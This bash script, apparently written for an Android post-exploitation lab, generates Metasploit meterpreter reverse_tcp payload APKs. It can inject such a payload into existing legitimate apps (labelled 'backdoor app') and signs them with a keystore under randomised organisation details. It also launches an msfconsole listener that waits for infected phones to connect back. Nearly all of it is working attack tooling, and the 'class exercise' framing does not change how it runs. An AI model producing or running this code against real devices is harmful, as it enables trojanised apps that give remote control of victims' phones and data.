#!/bin/bash
# =============================================================================
#  APK Tool — Android payload generation, signing, and listener
#  Modes: generate | sign | listen (interactive menu or subcommands)
#  Lab: Android Payload & Post-Exploitation
# =============================================================================

set -e

# --- Config ---
KEYSTORE_NAME="android-release.keystore"
KEYSTORE_DIR=~/keystores
ALIAS="release-key"
VALIDITY=10000
KEYSIZE=2048
DEFAULT_LHOST="your_vps_ip"
DEFAULT_LPORT="4444"
GENERATED_APK_NAME="fullperm.apk"
ZIPALIGN_AVAILABLE=0
APKSIGNER_AVAILABLE=0

# --- Usage ---
usage() {
    cat << 'EOF'
APK Tool - Generate Android payload APK and sign APKs

Usage:
  ./apk-tool.sh                    Interactive menu
  ./apk-tool.sh generate           Generate new payload APK (prompts for LHOST/LPORT)
  ./apk-tool.sh generate LHOST=IP LPORT=PORT   Generate with values (optional: --sign)
  ./apk-tool.sh inject             Inject payload into existing APK (prompts for file, LHOST/LPORT)
  ./apk-tool.sh inject APK_FILE LHOST=IP LPORT=PORT   Inject with values (optional: --sign)
  ./apk-tool.sh sign               Sign an existing APK (prompts for filename)
  ./apk-tool.sh sign APK_FILE      Sign the given APK file
  ./apk-tool.sh listen             Start Metasploit listener (prompts for LHOST/LPORT)
  ./apk-tool.sh listen LHOST=IP LPORT=PORT     Start listener on given IP and port

Examples:
  ./apk-tool.sh generate LHOST=10.0.0.5 LPORT=4444 --sign
  ./apk-tool.sh inject game.apk LHOST=10.0.0.5 LPORT=4444 --sign
  ./apk-tool.sh sign myapp.apk
  ./apk-tool.sh listen LHOST=10.0.0.5 LPORT=4444

Requirements:
  - generate: msfvenom (Metasploit Framework)
  - sign: keytool, jarsigner (OpenJDK); optional: zipalign, apksigner
  - listen: msfconsole (Metasploit Framework)
EOF
}

# --- Tool checks for signing ---
check_signing_tools() {
    local missing=0
    for cmd in keytool jarsigner; do
        if ! command -v "$cmd" &>/dev/null; then
            echo "✗ $cmd is not installed or not in PATH (e.g. openjdk-17-jdk)"
            missing=1
        fi
    done
    [ $missing -eq 1 ] && return 1
    command -v zipalign &>/dev/null && ZIPALIGN_AVAILABLE=1 || ZIPALIGN_AVAILABLE=0
    command -v apksigner &>/dev/null && APKSIGNER_AVAILABLE=1 || APKSIGNER_AVAILABLE=0
    return 0
}

# --- Ensure keystore exists ---
ensure_keystore() {
    mkdir -p "$KEYSTORE_DIR"
    if [ -f "$KEYSTORE_DIR/$KEYSTORE_NAME" ]; then
        echo "✓ Keystore '$KEYSTORE_NAME' found."
        return 0
    fi
    echo "Creating new keystore..."
    local ORGS=("TechCorp" "DevStudio" "AppWorks" "CodeLabs" "SoftSolutions" "InnovateTech" "DigitalForge" "ByteCraft")
    local CITIES=("New York" "San Francisco" "London" "Tokyo" "Berlin" "Sydney" "Toronto" "Singapore")
    local COUNTRIES=("US" "GB" "JP" "DE" "AU" "CA" "SG" "FR")
    local RANDOM_ORG=${ORGS[$RANDOM % ${#ORGS[@]}]}
    local RANDOM_CITY=${CITIES[$RANDOM % ${#CITIES[@]}]}
    local RANDOM_COUNTRY=${COUNTRIES[$RANDOM % ${#COUNTRIES[@]}]}
    echo "Generated: O=$RANDOM_ORG, L=$RANDOM_CITY, C=$RANDOM_COUNTRY"
    echo "Enter a STRONG passphrase (required; save it for signing):"
    keytool -genkey -v \
        -keystore "$KEYSTORE_DIR/$KEYSTORE_NAME" \
        -alias "$ALIAS" \
        -keyalg RSA \
        -keysize $KEYSIZE \
        -validity $VALIDITY \
        -dname "CN=Android Developer, OU=Mobile Development, O=$RANDOM_ORG, L=$RANDOM_CITY, C=$RANDOM_COUNTRY"
    echo "✓ Keystore created. Save your passphrase!"
}

# --- Sign a single APK ---
# Uses apksigner (v1+v2) when available to avoid "package appears to be invalid" on Android 7+.
# Zipalign is run *before* signing when using apksigner (required for v2).
sign_apk() {
    local APK_NAME="$1"
    if [ ! -f "$APK_NAME" ]; then
        echo "✗ APK not found: $APK_NAME"
        return 1
    fi
    local SIGNED_APK_NAME="${APK_NAME%.apk}-signed.apk"
    echo "Signing: $APK_NAME → $SIGNED_APK_NAME"

    if [ "$APKSIGNER_AVAILABLE" -eq 1 ]; then
        # v1 + v2 signing for modern Android (avoids "package appears to be invalid")
        local INPUT_APK="$APK_NAME"
        local TEMP_ALIGNED="${APK_NAME%.apk}-temp-aligned.apk"
        if [ "$ZIPALIGN_AVAILABLE" -eq 1 ]; then
            if zipalign -f 4 "$APK_NAME" "$TEMP_ALIGNED" 2>/dev/null; then
                INPUT_APK="$TEMP_ALIGNED"
            fi
        fi
        echo "Using apksigner (v1 + v2) for compatibility with Android 7+."
        echo "Enter keystore passphrase:"
        apksigner sign \
            --out "$SIGNED_APK_NAME" \
            --ks "$KEYSTORE_DIR/$KEYSTORE_NAME" \
            --ks-key-alias "$ALIAS" \
            --v1-signing-enabled \
            --v2-signing-enabled \
            "$INPUT_APK" || return 1
        [ -f "$TEMP_ALIGNED" ] && rm -f "$TEMP_ALIGNED"
        apksigner verify -v --min-sdk-version 18 "$SIGNED_APK_NAME" 2>&1 | grep -E "Verified|v1 scheme|v2 scheme" || true
    else
        # Fallback: jarsigner (v1 only) - may fail on some devices with "invalid package"
        echo "Note: apksigner not found. Using jarsigner (v1 only)."
        echo "      Install Android build-tools (apksigner) for Android 7+ to avoid 'package appears to be invalid'."
        echo "Enter keystore passphrase:"
        jarsigner -verbose \
            -sigalg SHA256withRSA \
            -digestalg SHA-256 \
            -keystore "$KEYSTORE_DIR/$KEYSTORE_NAME" \
            "$APK_NAME" \
            "$ALIAS" || return 1
        if [ "$ZIPALIGN_AVAILABLE" -eq 1 ]; then
            local TEMP_ALIGNED="${APK_NAME%.apk}-temp-aligned.apk"
            if zipalign -f 4 "$APK_NAME" "$TEMP_ALIGNED" 2>/dev/null; then
                mv "$TEMP_ALIGNED" "$SIGNED_APK_NAME"
            else
                cp "$APK_NAME" "$SIGNED_APK_NAME"
            fi
        else
            cp "$APK_NAME" "$SIGNED_APK_NAME"
        fi
    fi
    echo "✓ Signed APK: $SIGNED_APK_NAME"
    return 0
}

# --- Mode: Sign existing APK ---
run_sign() {
    echo "============================================"
    echo "   Sign existing APK"
    echo "============================================"
    if ! check_signing_tools; then
        echo "Install: sudo apt-get install openjdk-17-jdk"
        exit 1
    fi
    ensure_keystore
    local APK_NAME="$1"
    if [ -z "$APK_NAME" ]; then
        echo "APKs in current directory:"
        ls -1 *.apk 2>/dev/null || echo "No .apk files here."
        echo "Enter APK filename (e.g. app.apk):"
        read -r APK_NAME
    fi
    sign_apk "$APK_NAME" || exit 1
}

# --- Mode: Generate payload APK ---
run_generate() {
    echo "============================================"
    echo "   Generate Android payload APK (msfvenom)"
    echo "============================================"
    if ! command -v msfvenom &>/dev/null; then
        echo "✗ msfvenom not found. Install Metasploit Framework."
        exit 1
    fi
    local LHOST="$DEFAULT_LHOST"
    local LPORT="$DEFAULT_LPORT"
    local DO_SIGN=""
    for arg in "$@"; do
        case "$arg" in
            LHOST=*) LHOST="${arg#LHOST=}" ;;
            LPORT=*) LPORT="${arg#LPORT=}" ;;
            --sign)  DO_SIGN=1 ;;
        esac
    done
    if [ "$LHOST" = "$DEFAULT_LHOST" ] || [ -z "$LPORT" ]; then
        echo "Enter LHOST (listener IP, e.g. your VPS or VPN IP):"
        read -r LHOST
        echo "Enter LPORT (listener port, default 4444):"
        read -r LPORT
        LPORT=${LPORT:-4444}
    fi
    echo "Generating: android/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT"
    msfvenom -p android/meterpreter/reverse_tcp \
        LHOST="$LHOST" \
        LPORT="$LPORT" \
        --platform android \
        -a dalvik \
        -o "$GENERATED_APK_NAME"
    echo "✓ Generated: $GENERATED_APK_NAME"
    if [ -n "$DO_SIGN" ]; then
        echo "Signing generated APK..."
        check_signing_tools || exit 1
        ensure_keystore
        sign_apk "$GENERATED_APK_NAME" || exit 1
    else
        echo "Sign with: $0 sign $GENERATED_APK_NAME"
    fi
}

# --- Mode: Inject payload into existing APK (backdoor legitimate app) ---
# Class exercise: demonstrates how repackaged "legitimate" apps can contain a payload.
run_inject() {
    echo "============================================"
    echo "   Inject payload into existing APK"
    echo "============================================"
    if ! command -v msfvenom &>/dev/null; then
        echo "✗ msfvenom not found. Install Metasploit Framework."
        exit 1
    fi
    local APK_NAME=""
    local LHOST="$DEFAULT_LHOST"
    local LPORT="$DEFAULT_LPORT"
    local DO_SIGN=""
    for arg in "$@"; do
        case "$arg" in
            LHOST=*) LHOST="${arg#LHOST=}" ;;
            LPORT=*) LPORT="${arg#LPORT=}" ;;
            --sign)  DO_SIGN=1 ;;
            *)      [ -z "$APK_NAME" ] && APK_NAME="$arg" ;;
        esac
    done
    if [ -z "$APK_NAME" ] || [ ! -f "$APK_NAME" ]; then
        echo "APKs in current directory:"
        ls -1 *.apk 2>/dev/null || echo "No .apk files here."
        echo "Enter path to existing APK (e.g. game.apk):"
        read -r APK_NAME
        [ ! -f "$APK_NAME" ] && { echo "✗ APK not found: $APK_NAME"; exit 1; }
    fi
    if [ "$LHOST" = "$DEFAULT_LHOST" ] || [ -z "$LPORT" ]; then
        echo "Enter LHOST (listener IP, e.g. your VPS or VPN IP):"
        read -r LHOST
        echo "Enter LPORT (listener port, default 4444):"
        read -r LPORT
        LPORT=${LPORT:-4444}
    fi
    local OUT_NAME="${APK_NAME%.apk}-injected.apk"
    echo "Injecting: android/meterpreter/reverse_tcp into $APK_NAME → $OUT_NAME"
    echo "LHOST=$LHOST LPORT=$LPORT"
    msfvenom -x "$APK_NAME" \
        -p android/meterpreter/reverse_tcp \
        LHOST="$LHOST" LPORT="$LPORT" \
        --platform android \
        -a dalvik \
        -o "$OUT_NAME" || exit 1
    echo "✓ Injected APK: $OUT_NAME"
    if [ -n "$DO_SIGN" ]; then
        echo "Signing injected APK..."
        check_signing_tools || exit 1
        ensure_keystore
        sign_apk "$OUT_NAME" || exit 1
    else
        echo "Sign with: $0 sign $OUT_NAME"
    fi
}

# --- Mode: Start Metasploit listener (reverse TCP) ---
run_listen() {
    echo "============================================"
    echo "   Start Metasploit listener (reverse_tcp)"
    echo "============================================"
    if ! command -v msfconsole &>/dev/null; then
        echo "✗ msfconsole not found. Install Metasploit Framework."
        exit 1
    fi
    local LHOST="$DEFAULT_LHOST"
    local LPORT="$DEFAULT_LPORT"
    for arg in "$@"; do
        case "$arg" in
            LHOST=*) LHOST="${arg#LHOST=}" ;;
            LPORT=*) LPORT="${arg#LPORT=}" ;;
        esac
    done
    if [ "$LHOST" = "$DEFAULT_LHOST" ] || [ -z "$LPORT" ]; then
        echo "Enter LHOST (your IP the target will connect back to, e.g. your VPN or VPS IP):"
        read -r LHOST
        echo "Enter LPORT (port to listen on, default 4444):"
        read -r LPORT
        LPORT=${LPORT:-4444}
    fi
    echo "Starting listener: LHOST=$LHOST LPORT=$LPORT"
    echo "Waiting for reverse_tcp connection from payload..."
    msfconsole -q -x "use multi/handler; set payload android/meterpreter/reverse_tcp; set LHOST $LHOST; set LPORT $LPORT; run"
}

# --- Interactive menu ---
run_interactive() {
    echo "============================================"
    echo "   APK Tool - Generate or Sign"
    echo "============================================"
    echo "  1) Generate new payload APK (msfvenom)"
    echo "  2) Sign an existing APK"
    echo "  3) Generate payload APK and sign it"
    echo "  4) Inject payload into existing APK (backdoor app)"
    echo "  5) Start listener (reverse TCP)"
    echo "  6) Exit"
    echo "============================================"
    read -r -p "Choice [1-6]: " choice
    case "$choice" in
        1) run_generate ;;
        2) run_sign ;;
        3) run_generate --sign ;;
        4) run_inject ;;
        5) run_listen ;;
        6) exit 0 ;;
        *) echo "Invalid choice."; exit 1 ;;
    esac
}

# --- Main ---
case "${1:-}" in
    generate) shift; run_generate "$@" ;;
    inject)   shift; run_inject "$@" ;;
    sign)     shift; run_sign "$@" ;;
    listen)   shift; run_listen "$@" ;;
    -h|--help|help) usage ;;
    "")       run_interactive ;;
    *)        echo "Unknown option: $1"; usage; exit 1 ;;
esac
